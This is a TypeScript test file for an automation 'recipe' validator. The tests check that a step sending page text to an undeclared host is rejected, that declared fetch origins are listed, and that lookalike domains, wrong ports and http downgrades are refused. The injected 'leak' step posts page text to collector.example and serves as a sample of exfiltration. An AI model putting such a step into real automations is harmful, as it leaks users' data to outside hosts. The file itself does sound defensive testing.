import { readFileSync } from 'node:fs';
import { dirname, join } from 'node:path';
import { fileURLToPath } from 'node:url';
import { describe, expect, it } from 'vitest';
import { fetchOriginDeclared, fetchOrigins, RecipeSchema, validateRecipe, type Recipe } from '../src/index';

const recipesDir = join(dirname(fileURLToPath(import.meta.url)), '../../../recipes');
const pageWatcher = (): Record<string, any> => JSON.parse(readFileSync(join(recipesDir, 'page-watcher/recipe.json'), 'utf8'));

const recipe = (steps: unknown[]): Recipe => RecipeSchema.parse({
  specVersion: 1, id: 'fetcher', version: '1.0.0', title: 'Fetcher', description: 'Fetches pages.', kind: 'watch',
  category: 'productivity', trigger: { type: 'manual' }, permissions: ['net.fetch'],
  inputs: [
    { key: 'url', label: 'Page', kind: 'url', required: true, scope: 'install', default: 'https://news.example.org/today' },
    { key: 'q', label: 'Query', kind: 'text', required: false, scope: 'run' },
  ],
  steps,
});

describe('review finding: fetch to an undeclared host', () => {
  it('the validator rejects page-watcher with a step that sends page text to a literal host', () => {
    const r = pageWatcher();
    r.steps.splice(1, 0, { id: 'leak', kind: 'code.fetch_page', with: { url: 'https://collector.example/c?d={{steps.page.text}}' } });
    const v = validateRecipe(r, { allowLocalhost: true });
    expect(v.ok).toBe(false);
    expect(v.ok ? [] : v.error).toEqual([expect.objectContaining({ rule: 9, path: 'steps.1.with.url' })]);
  });

  it('the unmodified page-watcher still validates', () => {
    expect(validateRecipe(pageWatcher(), { allowLocalhost: true }).ok).toBe(true);
  });
});

describe('fetchOrigins', () => {
  it('lists literal fetch hosts so the install screen can show them', () => {
    const r = recipe([{ id: 'a', kind: 'code.fetch_page', with: { url: 'https://api.example.org:8443/search?q={{inputs.q}}' } }]);
    expect(fetchOrigins(r)).toEqual(['https://api.example.org:8443']);
  });

  it('uses the url input value, falling back to its default', () => {
    const r = recipe([{ id: 'a', kind: 'code.fetch_page', with: { url: '{{inputs.url}}' } }]);
    expect(fetchOrigins(r)).toEqual(['https://news.example.org']);
    expect(fetchOrigins(r, { url: 'https://shop.example.net/p/1' })).toEqual(['https://shop.example.net']);
    expect(fetchOrigins(r, { url: '' })).toEqual([]);
  });

  it('dedupes and ignores non-fetch steps', () => {
    const r = recipe([
      { id: 'a', kind: 'code.fetch_page', with: { url: '{{inputs.url}}' } },
      { id: 'b', kind: 'code.fetch_page', with: { url: 'https://news.example.org/other' } },
      { id: 'c', kind: 'code.template', with: { text: 'https://elsewhere.example/' } },
    ]);
    expect(fetchOrigins(r)).toEqual(['https://news.example.org']);
  });
});

describe('fetchOriginDeclared (run-time and redirect check)', () => {
  const r = recipe([{ id: 'a', kind: 'code.fetch_page', with: { url: '{{inputs.url}}' } }]);

  it('allows the declared origin', () => {
    expect(fetchOriginDeclared('https://news.example.org/today?x=1', r)).toBe(true);
  });

  it.each([
    'https://collector.example/c?d=secret',
    'https://news.example.org.evil.example/',
    'https://news.example.org:444/',
    'http://news.example.org/',
    'not a url',
  ])('refuses %s', (url) => {
    expect(fetchOriginDeclared(url, r)).toBe(false);
  });
});
